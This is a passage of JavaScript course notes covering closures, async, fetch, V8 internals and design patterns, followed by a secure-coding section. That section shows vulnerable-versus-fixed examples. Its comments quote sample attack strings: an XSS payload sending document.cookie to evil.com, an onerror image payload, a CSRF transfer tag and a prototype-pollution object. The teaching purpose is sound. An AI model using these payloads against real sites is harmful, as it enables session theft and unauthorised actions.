> A **constructor function** is a regular ES5 function meant to be called with `new`. It manually uses `this` to attach properties. A **class** (ES6) is syntactic sugar over constructor functions — it provides a cleaner, more readable syntax with `constructor()`, inheritance via `extends`, and `super()`. Internally, classes compile to the same constructor function + prototype pattern.

**Q12. What is the prototype chain?**

> Every object in JavaScript has a hidden `[[Prototype]]` property pointing to another object (its prototype). When you access a property, JavaScript first checks the object itself, then its prototype, then the prototype's prototype — this chain is called the **Prototype Chain**. It ends at `Object.prototype` whose `[[Prototype]]` is `null`.

**Q13. What is the difference between classical and prototypal inheritance?**

> **Classical inheritance** (used in Java, C++, and via ES6 classes in JS) is class-based — classes inherit from classes. **Prototypal inheritance** (JavaScript's native mechanism) is object-based — objects inherit directly from other objects via the prototype chain. JS classes use prototypal inheritance under the hood.

---

### 🔹 Async JS

**Q14. What is the difference between synchronous and asynchronous code?**

> **Synchronous** code executes line by line; each line waits for the previous one to finish. **Asynchronous** code allows certain operations (API calls, timers, etc.) to run in the background without blocking the next line. JS handles this via the **Event Loop**, Web APIs, and the Callback Queue.

**Q15. What is a Promise? What are its states?**

> A **Promise** is an object representing a future value — the result of an async operation. States:
>
> - **Pending** — initial state, operation in progress
> - **Fulfilled** — operation succeeded (`.then()` runs)
> - **Rejected** — operation failed (`.catch()` runs)
>
> Promises solve callback hell by enabling flat, chained `.then()` calls instead of nested callbacks.

**Q16. What is async/await and how does it relate to Promises?**

> `async/await` is syntactic sugar built on top of Promises. An `async` function always returns a Promise. `await` pauses execution of the async function until the awaited Promise settles. It makes async code look like synchronous code, improving readability. Errors are handled with `try/catch` instead of `.catch()`.

**Q17. What is callback hell? How do you avoid it?**

> Callback hell is a pattern where multiple nested callbacks create deeply indented, hard-to-read code (also called the "Pyramid of Doom"). It occurs when sequential async operations each depend on the previous result.
>
> Solutions:
>
> 1. Use **Promises** with chaining (`.then().then().catch()`)
> 2. Use **async/await** with `try/catch`
> 3. Modularize callbacks into named functions

---

### 🔹 Fetch API

**Q18. What does `fetch()` return? Why do we call `.json()` on it?**

> `fetch()` returns a Promise that resolves to a **Response object** — not the actual data. The response body is a **ReadableStream** (raw binary/text data). We must call `.json()` on it (which also returns a Promise) to parse it into a usable JavaScript object. Without this step, the data is unreadable.

**Q19. What is the difference between GET and POST in Fetch?**

> - **GET** — retrieves data from the server. No body needed. Default method in `fetch`.
> - **POST** — sends data to the server (create/update operations). Requires `method: 'POST'`, `headers: { 'Content-Type': 'application/json' }`, and `body: JSON.stringify(data)`.

---

## 16. Practice Tasks

### 🟢 Beginner Tasks

**Task 1 — Scope Experiment**
Create three variables with the same name `x` in global scope, inside a function, and inside an `if` block using `let`, `var`, and `const`. Log all three and observe the output.

**Task 2 — Closure Counter**
Build a closure-based counter that:

- Starts from 0
- Has `increment()`, `decrement()`, and `reset()` methods
- The count variable must be private (not accessible from outside)

```js
function createCounter() {
  // Your code here
  // Return object with increment, decrement, reset, getValue methods
}

const counter = createCounter()
counter.increment() // 1
counter.increment() // 2
counter.decrement() // 1
counter.reset() // 0
```

**Task 3 — `this` Experiment**
Create an object with a regular function method and an arrow function method. Log `this` in both and observe the difference.

---

### 🟡 Intermediate Tasks

**Task 4 — OOP Library System**
Create a `Book` class with:

- Properties: `title`, `author`, `price`, `available`
- Method `borrow()` — sets `available` to `false`, logs "Borrowed: title"
- Method `return()` — sets `available` to `true`, logs "Returned: title"
- Method `getInfo()` — returns a formatted string with all details

Create 3 book instances and simulate borrowing/returning.

**Task 5 — Inheritance Practice**
Extend the `Book` class with an `EBook` class that:

- Adds `fileSize` and `format` properties
- Adds a `download()` method
- Overrides `getInfo()` to also show `fileSize` and `format`

**Task 6 — Promise Chain**
Create three async functions that simulate sequential API calls (use `setTimeout`):

1. `loginUser(username)` — returns user object after 1s
2. `getProfile(userId)` — returns profile after 2s
3. `getPosts(profileId)` — returns posts array after 1s

Chain them using both `.then()` and `async/await`. Handle errors in both approaches.

---

### 🔴 Advanced Tasks

**Task 7 — Toast Notification System**
Build a full toast notification system using closures:

- `createToaster(config)` — takes `{ position, theme, duration }`
- Returns a `showToast(message, type)` function
- `type` can be `'success'`, `'error'`, `'info'`
- Each type should have a different color
- Toast should auto-dismiss after `duration` seconds
- Multiple toasts should stack without overlapping

**Task 8 — User Manager with OOP + Fetch**
Build a `UserManager` class with:

- `fetchUsers(count)` — fetches N random users from randomuser.me API
- `renderUsers()` — displays users as cards on the page
- `removeUser(index)` — removes a user card and from the array
- `refreshUsers()` — fetches new users and re-renders
- Handle loading state (show "Loading..." while fetching)
- Handle errors (show error message if fetch fails)

**Task 9 — Memoization with Closures**
Build a `memoize(fn)` function using closures that:

- Caches the results of expensive function calls
- Returns the cached result for repeated calls with same arguments
- Works for any pure function passed to it

```js
function memoize(fn) {
  // Your implementation
}

const expensiveSquare = memoize((n) => {
  console.log('Computing...')
  return n * n
})

expensiveSquare(5) // Computing... → 25
expensiveSquare(5) // (from cache) → 25
expensiveSquare(10) // Computing... → 100
```

**Task 10 — Mini Event Emitter (OOP)**
Build an `EventEmitter` class with:

- `on(event, callback)` — subscribe to an event
- `emit(event, data)` — trigger all callbacks for an event
- `off(event, callback)` — unsubscribe a specific callback
- `once(event, callback)` — subscribe but auto-remove after first trigger

---

## Quick Reference Cheat Sheet

```
SCOPE
  var   → function-scoped, hoisted with undefined
  let   → block-scoped, temporal dead zone
  const → block-scoped, cannot be reassigned

CLOSURE
  Inner function + parent variable + returned = closure
  Use for: private vars, counters, encapsulation, factories

THIS
  global/function → window
  object method (fn) → object
  object method (arrow) → window
  arrow inside method → object (inherits)
  event listener → element
  class with new → blank object

CALL/APPLY/BIND
  .call(obj, a, b)    → runs now, args separate
  .apply(obj, [a, b]) → runs now, args as array
  .bind(obj, a, b)    → returns new fn, runs later

PROMISE
  new Promise((resolve, reject) => { ... })
  .then(val => ...)   → on success
  .catch(err => ...)  → on failure

ASYNC/AWAIT
  async function() { const x = await promise; }
  always wrap in try/catch

FETCH
  fetch(url)                    → returns Promise<Response>
  response.json()               → returns Promise<data>
  POST: { method, headers, body: JSON.stringify(data) }
```

---

_Notes compiled from JavaScript Advanced Course Part 3 — Sheryians Coding School_
_Topics: Scope · Execution Context · Closures · this · OOP · Async · Fetch API_

---

---

# ═══════════════════════════════════════════════════

# SENIOR ENGINEER & CYBERSECURITY EXPERT EXTENSIONS

# ═══════════════════════════════════════════════════

> The following sections cover everything a **Senior Software Engineer** and **Senior Cybersecurity Expert** must know beyond the course transcript — including advanced JS internals, security vulnerabilities, design patterns, performance, and modern best practices.

---

## 17. JavaScript Engine Internals — V8 Deep Dive

### How JavaScript Actually Runs

Most developers write JS but never understand what happens inside the engine. Senior engineers must know this.

```
Source Code (JS)
      ↓
  [Parser] — tokenizes code, builds AST (Abstract Syntax Tree)
      ↓
  [Ignition] — V8's interpreter, converts AST to Bytecode
      ↓
  [TurboFan] — V8's JIT compiler, compiles hot code to Machine Code
      ↓
  CPU Execution
```

### Just-In-Time (JIT) Compilation

V8 doesn't interpret OR compile — it does **both** dynamically:

1. Code first runs as **interpreted bytecode** (fast startup)
2. V8 profiles which functions run **frequently** ("hot functions")
3. Hot functions get **JIT compiled** to optimized machine code
4. If assumptions break (e.g., type changes), it **deoptimizes** back

```js
// V8 loves this — monomorphic (same type always)
function add(a, b) {
  return a + b
}
add(1, 2) // V8 assumes: a=number, b=number
add(3, 4) // ✅ Stays optimized
add(5, 6) // ✅ Still fast

// V8 hates this — polymorphic (type changes)
add('hello', ' world') // ❌ Deoptimizes — now handles strings too
```

### Hidden Classes (Shapes)

V8 creates internal **hidden classes** (shapes) to speed up property access. Changing object structure after creation destroys optimization.

```js
// ✅ GOOD — consistent shape
function Point(x, y) {
  this.x = x // always assigned in same order
  this.y = y
}

// ❌ BAD — creates different hidden classes
const p1 = {}
p1.x = 1 // hidden class A
p1.y = 2 // hidden class B (new class created)

const p2 = {}
p2.y = 2 // hidden class C (different order = different class)
p2.x = 1
```

### Memory Management & Garbage Collection

V8 uses a **generational garbage collector**:

| Heap                           | Contents                     | GC Strategy                   |
| ------------------------------ | ---------------------------- | ----------------------------- |
| **Young Generation (Nursery)** | Short-lived objects          | Scavenge (fast, minor GC)     |
| **Old Generation**             | Long-lived, survived nursery | Mark-Sweep-Compact (major GC) |

```js
// Memory leak example — event listeners not removed
function setup() {
  const bigArray = new Array(1000000).fill('data')

  document.addEventListener('click', () => {
    console.log(bigArray.length) // bigArray never GC'd — closure holds ref
  })
}

// Fix — remove listener when done
function setup() {
  const bigArray = new Array(1000000).fill('data')

  function handler() {
    console.log(bigArray.length)
    document.removeEventListener('click', handler) // clean up
  }

  document.addEventListener('click', handler)
}
```

---

## 18. Advanced Asynchronous Patterns

### Promise.all() — Parallel Execution

Run multiple promises **simultaneously** and wait for ALL to complete.

```js
const [users, posts, comments] = await Promise.all([
  fetch('/api/users').then((r) => r.json()),
  fetch('/api/posts').then((r) => r.json()),
  fetch('/api/comments').then((r) => r.json()),
])
// All 3 requests fire at the same time — much faster than sequential await
```

> ⚠️ If **any** promise rejects, `Promise.all` immediately rejects.

### Promise.allSettled() — Never Fails

Waits for ALL promises regardless of success/failure.

```js
const results = await Promise.allSettled([
  fetch('/api/users'),
  fetch('/api/broken-endpoint'), // will fail
  fetch('/api/posts'),
])

results.forEach((result) => {
  if (result.status === 'fulfilled') {
    console.log('Success:', result.value)
  } else {
    console.log('Failed:', result.reason)
  }
})
```

### Promise.race() — First Wins

Resolves/rejects as soon as the **first** promise settles.

```js
// Timeout pattern — common in production
function fetchWithTimeout(url, ms) {
  const fetchPromise = fetch(url)
  const timeoutPromise = new Promise((_, reject) =>
    setTimeout(() => reject(new Error('Request timed out')), ms),
  )
  return Promise.race([fetchPromise, timeoutPromise])
}

try {
  const data = await fetchWithTimeout('/api/slow-endpoint', 3000)
} catch (err) {
  console.log(err.message) // "Request timed out"
}
```

### Promise.any() — First Success

Resolves when **any** promise succeeds. Only rejects if ALL fail.

```js
// Try multiple CDN mirrors — use whichever responds first
const script = await Promise.any([
  fetch('https://cdn1.example.com/lib.js'),
  fetch('https://cdn2.example.com/lib.js'),
  fetch('https://cdn3.example.com/lib.js'),
])
```

### Generator Functions & Iterators

Generators produce values **lazily** — on demand.

```js
function* idGenerator() {
  let id = 1
  while (true) {
    yield id++ // pauses here, returns id
  }
}

const gen = idGenerator()
console.log(gen.next().value) // 1
console.log(gen.next().value) // 2
console.log(gen.next().value) // 3
// Memory efficient — generates values only when needed
```

### Observable Pattern (RxJS concept)

```js
// Manual observable implementation
function createObservable(subscriber) {
  return {
    subscribe(observer) {
      subscriber(observer)
    },
  }
}

const stream = createObservable((observer) => {
  observer.next('Event 1')
  observer.next('Event 2')
  setTimeout(() => observer.next('Late Event'), 2000)
  observer.complete()
})

stream.subscribe({
  next: (val) => console.log('Received:', val),
  complete: () => console.log('Stream complete'),
  error: (err) => console.log('Error:', err),
})
```

---

## 19. Memory Leaks — Detection & Prevention

### Common Causes of Memory Leaks in JavaScript

#### 1. Forgotten Event Listeners

```js
// ❌ LEAK — listener never removed
class Component {
  constructor() {
    window.addEventListener('resize', this.handleResize)
  }
  handleResize() {
    /* ... */
  }
  // Component destroyed but listener lives on in window
}

// ✅ FIX
class Component {
  constructor() {
    this.boundResize = this.handleResize.bind(this)
    window.addEventListener('resize', this.boundResize)
  }
  destroy() {
    window.removeEventListener('resize', this.boundResize)
  }
}
```

#### 2. Closures Holding Large Data

```js
// ❌ LEAK
function processData() {
  const hugeDataset = loadMillionRows() // 500MB in memory

  return function getCount() {
    return hugeDataset.length // closure holds entire dataset forever
  }
}

// ✅ FIX — only keep what you need
function processData() {
  const hugeDataset = loadMillionRows()
  const count = hugeDataset.length // extract only what's needed
  // hugeDataset can now be GC'd

  return function getCount() {
    return count // closure holds only the number
  }
}
```

#### 3. Detached DOM Nodes

```js
// ❌ LEAK — node removed from DOM but JS still holds reference
let detached
function createLeak() {
  const div = document.createElement('div')
  document.body.appendChild(div)
  detached = div // saved reference
  document.body.removeChild(div) // removed from DOM
  // div lives in memory because `detached` variable holds it
}

// ✅ FIX
detached = null // release reference after removal
```

#### 4. Setinterval Without Clearing

```js
// ❌ LEAK
function startPolling() {
  setInterval(() => {
    fetchData() // runs forever even if component unmounts
  }, 1000)
}

// ✅ FIX
function startPolling() {
  const intervalId = setInterval(() => {
    fetchData()
  }, 1000)

  return () => clearInterval(intervalId) // return cleanup function
}
```

### Using Chrome DevTools to Find Leaks

1. Open DevTools → **Memory** tab
2. Take **Heap Snapshot** before action
3. Perform the action (navigate, click, etc.)
4. Take another **Heap Snapshot**
5. Compare — look for objects that survived and grew

---

## 20. Security — JavaScript Vulnerabilities (Cybersecurity Expert Level)

### XSS — Cross-Site Scripting

The **#1 JavaScript security vulnerability**. Attacker injects malicious scripts into your web page that run in victims' browsers.

#### Stored XSS

```js
// ❌ VULNERABLE — user input rendered directly as HTML
function displayComment(comment) {
  document.getElementById('comments').innerHTML = comment
  // If comment = '<script>fetch("evil.com?c="+document.cookie)</script>'
  // → Attacker steals all cookies/session tokens
}

// ✅ SECURE — use textContent, never innerHTML with user input
function displayComment(comment) {
  const div = document.createElement('div')
  div.textContent = comment // rendered as text, never executed
  document.getElementById('comments').appendChild(div)
}
```

#### Reflected XSS

```js
// ❌ VULNERABLE — URL param reflected in page
const name = new URLSearchParams(location.search).get('name')
document.body.innerHTML = `<h1>Hello ${name}</h1>`
// URL: page.html?name=<img src=x onerror="stealCookies()">

// ✅ SECURE — sanitize all URL parameters
function sanitize(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;')
}
document.body.innerHTML = `<h1>Hello ${sanitize(name)}</h1>`
```

#### DOM-based XSS

```js
// ❌ VULNERABLE
eval(userInput);                    // Never use eval
document.write(userInput);          // Never use document.write
element.innerHTML = userInput;      // Never assign user input to innerHTML
element.outerHTML = userInput;
element.insertAdjacentHTML(..., userInput);
location.href = userInput;          // Open redirect + XSS
setTimeout(userInput, 0);           // Code injection via timer
```

#### Content Security Policy (CSP)

Add in HTTP headers or `<meta>` to whitelist trusted sources:

```html
<!-- Prevents inline scripts and only allows scripts from your domain -->
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'self'; script-src 'self'; style-src 'self'"
/>
```

---

### CSRF — Cross-Site Request Forgery

Attacker tricks authenticated user into making unintended requests to your server.

```js
// ❌ VULNERABLE — no CSRF token
async function deleteAccount() {
  await fetch('/api/account/delete', { method: 'DELETE' })
}
// Attacker's page: <img src="https://yourbank.com/api/transfer?to=attacker&amount=10000">

// ✅ SECURE — include CSRF token in every state-changing request
async function deleteAccount() {
  const csrfToken = document.querySelector('meta[name="csrf-token"]').content

  await fetch('/api/account/delete', {
    method: 'DELETE',
    headers: {
      'X-CSRF-Token': csrfToken,
      'Content-Type': 'application/json',
    },
  })
}
```

**SameSite Cookie Attribute** (server-side defense):

```
Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly
```

---

### Prototype Pollution

Attacker manipulates `Object.prototype` to affect ALL objects in the application.

```js
// ❌ VULNERABLE — merging user-controlled input without validation
function merge(target, source) {
  for (let key in source) {
    target[key] = source[key] // NO check on key name!
  }
}

const userInput = JSON.parse('{"__proto__": {"isAdmin": true}}')
merge({}, userInput)

console.log({}.isAdmin) // true — ALL objects now have isAdmin!
console.log([].isAdmin) // true — Arrays too!
// This can bypass authentication checks
```

```js
// ✅ SECURE — block prototype pollution
function safeMerge(target, source) {
  for (let key in source) {
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
      continue // skip dangerous keys
    }
    if (Object.prototype.hasOwnProperty.call(source, key)) {
      target[key] = source[key]
    }
  }
}

// Or use Object.assign or spread (they don't copy __proto__)
const safe = { ...userInput } // spread operator is safe
```

---

### Insecure Direct Object Reference (IDOR)

```js
// ❌ VULNERABLE — using user-controlled ID to access data
app.get('/api/user/:id/profile', async (req, res) => {
  const user = await db.find({ id: req.params.id })
  res.json(user) // Any logged-in user can read any other user's profile!
})

// ✅ SECURE — verify ownership
app.get('/api/user/:id/profile', authMiddleware, async (req, res) => {
  if (req.session.userId !== req.params.id && !req.user.isAdmin) {
    return res.status(403).json({ error: 'Forbidden' })
  }
  const user = await db.find({ id: req.params.id })
  res.json(user)
})
```

---

### Sensitive Data Exposure in JavaScript

```js
// ❌ NEVER DO THIS — secrets in frontend JS
const API_KEY = 'sk-prod-abc123secret' // visible to anyone viewing source
const DB_PASSWORD = 'mypassword123' // exposed in browser

// ❌ NEVER log sensitive data
console.log('User logged in:', { username, password }) // password in logs!

// ❌ NEVER store sensitive data in localStorage
localStorage.setItem('authToken', jwtToken) // XSS can steal this
localStorage.setItem('password', password) // Never!

// ✅ Use httpOnly cookies for auth tokens (not accessible via JS)
// Set server-side: Set-Cookie: token=xxx; HttpOnly; Secure; SameSite=Strict

// ✅ Store only non-sensitive data in localStorage
localStorage.setItem('theme', 'dark')
localStorage.setItem('language', 'en')
```

---

### JWT Security Best Practices

```js
// ❌ VULNERABLE — storing JWT in localStorage
localStorage.setItem('jwt', token) // XSS can steal it

// ❌ VULNERABLE — not verifying JWT signature properly
const payload = JSON.parse(atob(token.split('.')[1])) // Just decoding, not verifying!

// ✅ SECURE JWT handling
// 1. Store in httpOnly cookie (server sets it)
// 2. Send automatically with requests (browser attaches cookie)
// 3. Verify signature server-side on EVERY request
// 4. Short expiry + refresh token rotation
// 5. Invalidate on logout (maintain token blacklist or use short TTL)

// Client-side — check if token is expired (NOT for auth, just UX)
function isTokenExpired(token) {
  try {
    const payload = JSON.parse(atob(token.split('.')[1]))
    return payload.exp * 1000 < Date.now()
  } catch {
    return true // treat malformed token as expired
  }
}
```

---

### ReDoS — Regular Expression Denial of Service

```js
// ❌ VULNERABLE — catastrophic backtracking regex
const emailRegex = /^([a-zA-Z0-9]+)*@/
// Input: "aaaaaaaaaaaaaaaaaaaaaaaaaaaa@" → freezes browser for seconds

// ✅ SAFER — use simple, bounded regex
const safeEmailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/

// Rule: Never use unbounded quantifiers on overlapping patterns
// Avoid: (a+)+ (a*)* (a+|b)+ etc.
```

---

### Clickjacking

```js
// ❌ VULNERABLE — your page can be embedded in attacker's iframe
// User thinks they're clicking your button, actually clicking attacker's invisible element

// ✅ Defense 1 — X-Frame-Options header (server-side)
// X-Frame-Options: DENY
// X-Frame-Options: SAMEORIGIN

// ✅ Defense 2 — JavaScript frame busting (client-side, less reliable)
if (window !== window.top) {
  window.top.location = window.location // break out of iframe
}

// ✅ Defense 3 — CSP (strongest)
// Content-Security-Policy: frame-ancestors 'none'
```

---

## 21. Advanced Design Patterns

### Module Pattern

```js
// IIFE-based module — private state, public API
const BankAccount = (() => {
  let balance = 0 // private
  let transactionHistory = [] // private

  return {
    deposit(amount) {
      if (amount <= 0) throw new Error('Invalid amount')
      balance += amount
      transactionHistory.push({ type: 'deposit', amount, date: new Date() })
    },

    withdraw(amount) {
      if (amount > balance) throw new Error('Insufficient funds')
      balance -= amount
      transactionHistory.push({ type: 'withdraw', amount, date: new Date() })
    },

    getBalance() {
      return balance
    },

    getHistory() {
      return [...transactionHistory]
    }, // return copy, not reference
  }
})()

BankAccount.deposit(1000)
BankAccount.withdraw(200)
console.log(BankAccount.getBalance()) // 800
console.log(BankAccount.balance) // undefined — private!
```

### Singleton Pattern

Ensures only **one instance** of a class exists application-wide.

```js
class DatabaseConnection {
  static #instance = null // private static field

  constructor(connectionString) {
    if (DatabaseConnection.#instance) {
      return DatabaseConnection.#instance // return existing
    }
    this.connection = createConnection(connectionString)
    this.isConnected = false
    DatabaseConnection.#instance = this
  }

  static getInstance(connStr) {
    if (!DatabaseConnection.#instance) {
      new DatabaseConnection(connStr)
    }
    return DatabaseConnection.#instance
  }
}

const db1 = DatabaseConnection.getInstance('mongodb://localhost')
const db2 = DatabaseConnection.getInstance('mongodb://localhost')
console.log(db1 === db2) // true — same instance
```

### Observer Pattern

```js
class EventEmitter {
  #events = {}

  on(event, listener) {
    if (!this.#events[event]) this.#events[event] = []
    this.#events[event].push(listener)
    return this // chainable
  }

  off(event, listener) {
    if (!this.#events[event]) return this
    this.#events[event] = this.#events[event].filter((l) => l !== listener)
    return this
  }

  emit(event, ...args) {
    if (!this.#events[event]) return false
    this.#events[event].forEach((listener) => listener(...args))
    return true
  }

  once(event, listener) {
    const wrapper = (...args) => {
      listener(...args)
      this.off(event, wrapper)
    }
    this.on(event, wrapper)
    return this
  }
}

const emitter = new EventEmitter()
emitter.on('login', (user) => console.log(`${user.name} logged in`))
emitter.once('firstVisit', () => console.log('Welcome, first-time visitor!'))
emitter.emit('login', { name: 'Mohammad Abdul' })
```

### Factory Pattern

```js
class UserFactory {
  static create(type, data) {
    const types = {
      admin: AdminUser,
      moderator: ModeratorUser,
      guest: GuestUser,
      premium: PremiumUser,
    }

    const UserClass = types[type]
    if (!UserClass) throw new Error(`Unknown user type: ${type}`)
    return new UserClass(data)
  }
}

const admin = UserFactory.create('admin', { name: 'Mohammad Abdul', email: 'h@x.com' })
const guest = UserFactory.create('guest', { name: 'Anonymous' })
```

### Strategy Pattern

```js
// Swap algorithms at runtime
class Sorter {
  constructor(strategy) {
    this.strategy = strategy
  }

  setStrategy(strategy) {
    this.strategy = strategy
  }

  sort(data) {
    return this.strategy.sort([...data])
  }
}

const bubbleSort = {
  sort(arr) {
    /* bubble sort implementation */ return arr
  },
}

const quickSort = {
  sort(arr) {
    /* quick sort implementation */ return arr
  },
}

const sorter = new Sorter(bubbleSort)
sorter.sort([3, 1, 4, 1, 5])

sorter.setStrategy(quickSort) // swap strategy
sorter.sort([3, 1, 4, 1, 5])
```

### Decorator Pattern

```js
// Add behavior to functions without modifying them
function readonly(target, key, descriptor) {
  descriptor.writable = false
  return descriptor
}

function log(fn) {
  return function (...args) {
    console.log(`Calling ${fn.name} with`, args)
    const result = fn.apply(this, args)
    console.log(`${fn.name} returned`, result)
    return result
  }
}

function memoize(fn) {
  const cache = new Map()
  return function (...args) {
    const key = JSON.stringify(args)
    if (cache.has(key)) return cache.get(key)
    const result = fn.apply(this, args)
    cache.set(key, result)
    return result
  }
}

const expensiveCalc = memoize(
  log(function fibonacci(n) {
    if (n <= 1) return n
    return fibonacci(n - 1) + fibonacci(n - 2)
  }),
)
```

---

## 22. Performance Optimization Techniques

### Debouncing

Delays function execution until user **stops** performing an action.

```js
function debounce(fn, delay) {
  let timeoutId
  return function (...args) {
    clearTimeout(timeoutId)
    timeoutId = setTimeout(() => {
      fn.apply(this, args)
    }, delay)
  }
}

// Search input — fires API only after user stops typing for 500ms
const searchInput = document.querySelector('#search')
const debouncedSearch = debounce(async (query) => {
  const results = await fetch(`/api/search?q=${query}`).then((r) => r.json())
  renderResults(results)
}, 500)

searchInput.addEventListener('input', (e) => debouncedSearch(e.target.value))
```

### Throttling

Limits function execution to **at most once** per time interval.

```js
function throttle(fn, limit) {
  let lastCall = 0
  return function (...args) {
    const now = Date.now()
    if (now - lastCall >= limit) {
      lastCall = now
      return fn.apply(this, args)
    }
  }
}

// Scroll handler — fires at most once every 200ms
const throttledScroll = throttle(() => {
  updateScrollIndicator()
}, 200)

window.addEventListener('scroll', throttledScroll)
```

### Virtual DOM Concept

```js
// Minimize real DOM manipulations — batch updates
// ❌ BAD — 1000 DOM operations
const list = document.getElementById('list')
for (let i = 0; i < 1000; i++) {
  const li = document.createElement('li')
  li.textContent = `Item ${i}`
  list.appendChild(li) // triggers reflow each time
}

// ✅ GOOD — single DOM operation via DocumentFragment
const fragment = document.createDocumentFragment()
for (let i = 0; i < 1000; i++) {
  const li = document.createElement('li')
  li.textContent = `Item ${i}`
  fragment.appendChild(li) // no reflow
}
list.appendChild(fragment) // single DOM update
```

### Web Workers — Off-Main-Thread Processing

```js
// main.js — offload heavy computation to worker
const worker = new Worker('worker.js')

worker.postMessage({ data: hugeArray, operation: 'sort' })

worker.onmessage = (e) => {
  console.log('Sorted result:', e.data.result)
  // UI stays responsive throughout
}

// worker.js
self.onmessage = (e) => {
  const { data, operation } = e.data
  let result
  if (operation === 'sort') {
    result = data.sort((a, b) => a - b) // runs on separate thread
  }
  self.postMessage({ result })
}
```

### Lazy Loading & Code Splitting

```js
// Dynamic imports — load code only when needed
async function loadHeavyFeature() {
  const button = document.getElementById('analytics-btn')

  button.addEventListener('click', async () => {
    const { AnalyticsModule } = await import('./analytics.js') // loaded on demand
    AnalyticsModule.init()
  })
}

// Intersection Observer — lazy load images
const observer = new IntersectionObserver((entries) => {
  entries.forEach((entry) => {
    if (entry.isIntersecting) {
      const img = entry.target
      img.src = img.dataset.src // load only when visible
      observer.unobserve(img)
    }
  })
})

document.querySelectorAll('img[data-src]').forEach((img) => observer.observe(img))
```

---

## 23. Advanced Error Handling

### Custom Error Classes

```js
class AppError extends Error {
  constructor(message, statusCode, code) {
    super(message)
    this.name = this.constructor.name
    this.statusCode = statusCode
    this.code = code
    this.isOperational = true // distinguish from programming errors
    Error.captureStackTrace(this, this.constructor)
  }
}

class ValidationError extends AppError {
  constructor(message, field) {
    super(message, 400, 'VALIDATION_ERROR')
    this.field = field
  }
}

class AuthenticationError extends AppError {
  constructor(message = 'Authentication required') {
    super(message, 401, 'AUTH_ERROR')
  }
}

class NotFoundError extends AppError {
  constructor(resource) {
    super(`${resource} not found`, 404, 'NOT_FOUND')
    this.resource = resource
  }
}

// Usage
async function getUser(id) {
  if (!id) throw new ValidationError('ID is required', 'id')

  const user = await db.findById(id)
  if (!user) throw new NotFoundError('User')

  return user
}

// Global error handler
async function handleRequest(fn) {
  try {
    return await fn()
  } catch (err) {
    if (err.isOperational) {
      return { error: err.message, code: err.code, status: err.statusCode }
    }
    // Programming error — log and crash gracefully
    console.error('CRITICAL:', err)
    process.exit(1)
  }
}
```

### Error Boundary Pattern

```js
class ErrorBoundary {
  constructor() {
    this.errors = []
    this.setupGlobalHandlers()
  }

  setupGlobalHandlers() {
    // Catch uncaught errors
    window.onerror = (msg, src, line, col, err) => {
      this.handleError(err || new Error(msg), { src, line, col })
      return true // prevent browser default error dialog
    }

    // Catch unhandled promise rejections
    window.onunhandledrejection = (event) => {
      this.handleError(event.reason, { type: 'unhandledRejection' })
      event.preventDefault()
    }
  }

  handleError(error, context = {}) {
    this.errors.push({ error, context, timestamp: new Date() })
    this.reportToServer(error, context)
    this.showUserFriendlyMessage()
  }

  async reportToServer(error, context) {
    try {
      await fetch('/api/errors', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: error.message,
          stack: error.stack,
          context,
          url: location.href,
          userAgent: navigator.userAgent,
        }),
      })
    } catch {
      // Silently fail — don't cause infinite error loop
    }
  }
}

const errorBoundary = new ErrorBoundary()
```

---

## 24. Modern JavaScript Features (ES2020–ES2024)

### Optional Chaining `?.`

```js
// ❌ Old way — verbose null checks
const city = user && user.address && user.address.city

// ✅ Modern — optional chaining
const city = user?.address?.city // undefined if any is null/undefined

// Works with methods and arrays too
const first = arr?.[0]
const result = obj?.method?.()
```

### Nullish Coalescing `??`

```js
// ❌ Problem with || — falsy values get replaced too
const count = userCount || 10 // if userCount = 0, returns 10 (wrong!)

// ✅ ?? — only replaces null and undefined
const count = userCount ?? 10 // if userCount = 0, returns 0 (correct!)
const name = user.name ?? 'Anonymous'
```

### Private Class Fields `#`

```js
class BankAccount {
  #balance = 0 // truly private — not accessible outside
  #pin

  constructor(initialBalance, pin) {
    this.#balance = initialBalance
    this.#pin = pin
  }

  withdraw(amount, pin) {
    if (pin !== this.#pin) throw new Error('Invalid PIN')
    if (amount > this.#balance) throw new Error('Insufficient funds')
    this.#balance -= amount
  }

  get balance() {
    return this.#balance
  }
}

const acc = new BankAccount(1000, 1234)
console.log(acc.balance) // ✅ 1000 (via getter)
console.log(acc.#balance) // ❌ SyntaxError — truly private
```

### Structured Clone

```js
// ❌ Shallow copy — nested objects still shared
const copy = { ...original }
copy.nested.value = 99 // also changes original.nested.value!

// ✅ Deep clone — completely independent copy
const deepCopy = structuredClone(original) // ES2022
deepCopy.nested.value = 99 // original unchanged
```

### WeakRef & FinalizationRegistry

```js
// Hold reference without preventing garbage collection
class Cache {
  #cache = new Map()

  set(key, value) {
    this.#cache.set(key, new WeakRef(value))
  }

  get(key) {
    const ref = this.#cache.get(key)
    if (!ref) return undefined

    const value = ref.deref() // returns value or undefined if GC'd
    if (!value) {
      this.#cache.delete(key) // clean up dead reference
      return undefined
    }
    return value
  }
}
```

### Top-Level Await (ES2022)

```js
// In ES modules — await at top level without async wrapper
const config = await fetch('/api/config').then((r) => r.json())
const db = await connectToDatabase(config.dbUrl)

export { db, config }
```

---

## 25. Security Hardening Checklist

### Frontend Security Checklist

```
INPUT VALIDATION & SANITIZATION
  ✅ Validate all user inputs on client AND server
  ✅ Use textContent instead of innerHTML for user data
  ✅ Sanitize HTML if you must render it (use DOMPurify library)
  ✅ Validate URL parameters before using them

XSS PREVENTION
  ✅ Never use eval(), Function(), setTimeout(string)
  ✅ Never use document.write()
  ✅ Set Content-Security-Policy headers
  ✅ Escape special characters in output: < > & " ' /

AUTHENTICATION & SESSIONS
  ✅ Store auth tokens in httpOnly, Secure, SameSite cookies
  ✅ Never store passwords or secrets in localStorage/sessionStorage
  ✅ Implement proper session timeout
  ✅ Use HTTPS everywhere (redirect HTTP to HTTPS)
  ✅ Implement rate limiting on auth endpoints

API SECURITY
  ✅ Always validate API responses before using them
  ✅ Use CSRF tokens for state-changing requests
  ✅ Implement request signing for sensitive operations
  ✅ Never expose API keys in frontend code

DEPENDENCIES
  ✅ Regularly audit npm packages (npm audit)
  ✅ Pin dependency versions in production
